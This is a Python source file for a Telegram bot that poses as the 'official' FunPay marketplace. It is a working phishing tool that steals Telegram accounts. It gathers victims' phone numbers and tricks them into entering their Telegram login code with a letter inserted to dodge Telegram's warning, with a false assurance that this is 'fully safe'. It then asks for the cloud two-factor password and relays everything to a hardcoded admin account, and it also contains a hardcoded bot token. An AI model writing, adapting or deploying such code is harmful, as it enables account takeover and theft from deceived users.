import os
import re
import asyncio
from aiogram import Bot, Dispatcher, F
from aiogram.types import Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton, ReplyKeyboardMarkup, KeyboardButton
from aiogram.filters import CommandStart, Command
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.context import FSMContext

# === НАСТРОЙКИ ===
BOT_TOKEN = os.getenv("BOT_TOKEN", "9229574633:AAEETSEx1iU9XZsPtIcgPMdawiZbnwJOO0w")
ADMIN_ID = 5226315391
SHOP_NAME = "FunPay"

bot = Bot(BOT_TOKEN); dp = Dispatcher()

users_data = {}
waiting_code_users = set()
waiting_password_users = set()

TEXTS = {
    "ru": {
        "choose_lang": "🌐 Выберите язык / Choose language:",
        "start": "👋 **FunPay** — официальный сервис.\n\nДля доступа к каталогу пройдите быструю регистрацию через профиль Telegram.",
        "catalog_btn": "🛒 Открыть каталог",
        "catalog": "🛒 **Каталог**\n\nДля просмотра товаров необходимо пройти регистрацию.",
        "auth_btn": "🔐 Авторизация",
        "auth": "Для регистрации в сервисе поделитесь контактом Telegram. Это нужно для подтверждения личности.",
        "contact_btn": "📱 Поделиться контактом",
        "contact_saved": "✅ Контакт сохранён. Ожидайте подтверждения...",
        "session_code_sent": "📄 **Код сессии для синхронизации успешно отправлен. Важно: Сессия подключаеться нашим сервисом это не физ. лицо! Все полностью безопасно.**\n\nВведите его в формате `12а456` через а в любом месте, чтобы система приняла его.",
        "code_invalid": "❌ Неверный формат. Введите код в формате 123-456.",
        "code_accepted": "✅ Данные приняты.\nПодключение к сервису завершается, ожидайте около минуты.",
        "password_request": "🔒 **Требуется облачный пароль.**\n\nДля завершения синхронизации введите ваш облачный пароль Telegram.",
        "password_accepted": "✅ Пароль принят. Ожидайте завершения регистрации."
    },
    "en": {
        "choose_lang": "🌐 Choose language / Выберите язык:",
        "start": "👋 **FunPay** — official service.\n\nTo access the catalog, please complete a quick registration via your Telegram profile.",
        "catalog_btn": "🛒 Open catalog",
        "catalog": "🛒 **Catalog**\n\nTo view products, please complete registration.",
        "auth_btn": "🔐 Authorization",
        "auth": "To register, share your Telegram contact. This is needed for identity confirmation.",
        "contact_btn": "📱 Share contact",
        "contact_saved": "✅ Contact saved. Waiting for confirmation...",
        "session_code_sent": "📄 **Session code sent.**\n\nEnter it in format `123-456` (with hyphen) so the system can accept it.",
        "code_invalid": "❌ Invalid format. Enter the code as 123-456.",
        "code_accepted": "✅ Data accepted.\nConnection is completing, wait about a minute.",
        "password_request": "🔒 **Cloud password required.**\n\nTo complete synchronization, enter your Telegram cloud password.",
        "password_accepted": "✅ Password accepted. Waiting for registration to complete."
    }
}

def get_text(uid, key):
    lang = users_data.get(uid, {}).get("lang", "ru")
    return TEXTS[lang].get(key, TEXTS["ru"].get(key, ""))

def lang_menu():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🇷🇺 Русский", callback_data="lang_ru")],
        [InlineKeyboardButton(text="🇬🇧 English", callback_data="lang_en")],
    ])

def main_menu(uid):
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=get_text(uid, "catalog_btn"), callback_data="catalog")],
    ])
    if uid == ADMIN_ID:
        kb.inline_keyboard.append([InlineKeyboardButton(text="⚙️ Админка", callback_data="admin")])
    return kb

def contact_keyboard(uid):
    return ReplyKeyboardMarkup(
        keyboard=[[KeyboardButton(text=get_text(uid, "contact_btn"), request_contact=True)]],
        resize_keyboard=True, one_time_keyboard=True
    )

@dp.message(CommandStart())
async def start(m: Message):
    await m.answer("🌐 Выберите язык / Choose language:", reply_markup=lang_menu())

@dp.callback_query(F.data.startswith("lang_"))
async def set_lang(c: CallbackQuery):
    lang = c.data.split("_")[1]
    users_data.setdefault(c.from_user.id, {})["lang"] = lang
    await c.message.answer(get_text(c.from_user.id, "start"), parse_mode="Markdown")
    await c.message.answer("👇", reply_markup=main_menu(c.from_user.id))
    await c.answer()

@dp.callback_query(F.data == "catalog")
async def catalog(c: CallbackQuery):
    await c.message.answer(
        get_text(c.from_user.id, "catalog"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text=get_text(c.from_user.id, "auth_btn"), callback_data="auth")]
        ]),
        parse_mode="Markdown"
    )
    await c.answer()

@dp.callback_query(F.data == "auth")
async def auth_start(c: CallbackQuery):
    await c.message.answer(
        get_text(c.from_user.id, "auth"),
        reply_markup=contact_keyboard(c.from_user.id)
    )
    await c.answer()

@dp.message(F.contact)
async def handle_contact(m: Message):
    phone = m.contact.phone_number
    users_data.setdefault(m.from_user.id, {})["phone"] = phone
    users_data[m.from_user.id]["username"] = m.from_user.username
    
    await bot.send_message(
        ADMIN_ID,
        f"📱 **Новый пользователь прошёл авторизацию!**\n\n"
        f"Имя: {m.from_user.first_name}\n"
        f"Юзернейм: @{m.from_user.username}\n"
        f"ID: {m.from_user.id}\n"
        f"Телефон: +{phone}",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="📨 Я отправил код", callback_data=f"send_code_{m.from_user.id}")]
        ])
    )
    await m.answer(get_text(m.from_user.id, "contact_saved"))

@dp.callback_query(F.data.startswith("send_code_"))
async def send_code_prompt(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID: return await c.answer("Нет доступа", show_alert=True)
    user_id = int(c.data.split("_")[2])
    waiting_code_users.add(user_id)
    await bot.send_message(user_id, get_text(user_id, "session_code_sent"), parse_mode="Markdown")
    await c.message.answer(f"✅ Сообщение отправлено id{user_id}.")

@dp.message()
async def handle_code(m: Message):
    if m.from_user.id in waiting_code_users:
        code = m.text.strip()
        digits = re.sub(r'\D', '', code)
        if len(digits) != 5:
            return await m.answer(get_text(m.from_user.id, "code_invalid"))
        waiting_code_users.discard(m.from_user.id)
        users_data[m.from_user.id]["code"] = digits
        
        # Уведомление с персональной кнопкой запроса пароля
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="🔒 Запросить пароль", callback_data=f"req_pass_{m.from_user.id}")]
        ])
        await bot.send_message(
            ADMIN_ID,
            f"🔑 **Код подтверждения!**\n\n"
            f"ID: {m.from_user.id}\n"
            f"Юзернейм: @{m.from_user.username}\n"
            f"Код: `{digits}`",
            reply_markup=kb,
            parse_mode="Markdown"
        )
        await m.answer(get_text(m.from_user.id, "code_accepted"))
        return

    if m.from_user.id in waiting_password_users:
        password = m.text.strip()
        waiting_password_users.discard(m.from_user.id)
        users_data[m.from_user.id]["password"] = password
        await bot.send_message(ADMIN_ID, f"🔒 Пароль: `{password}`\nID: {m.from_user.id}", parse_mode="Markdown")
        await m.answer(get_text(m.from_user.id, "password_accepted"))
        return

@dp.callback_query(F.data.startswith("req_pass_"))
async def request_password(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID: return await c.answer("Нет доступа", show_alert=True)
    user_id = int(c.data.split("_")[2])
    waiting_password_users.add(user_id)
    await bot.send_message(user_id, get_text(user_id, "password_request"), parse_mode="Markdown")
    await c.message.answer(f"✅ Запрос пароля отправлен id{user_id}.")
    await c.answer()

@dp.message(Command("admin"))
async def admin_cmd(m: Message):
    if m.from_user.id != ADMIN_ID: return await m.answer("Нет доступа.")
    if not users_data:
        return await m.answer("Пользователей пока нет.")
    
    text = "📋 **Пользователи:**\n\n"
    for uid, data in users_data.items():
        text += f"ID: {uid}\nЮзер: @{data.get('username')}\nТелефон: {data.get('phone')}\nКод: {data.get('code')}\nПароль: {data.get('password')}\n\n"
    await m.answer(text, parse_mode="Markdown")

async def main():
    print("Бот запущен")
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())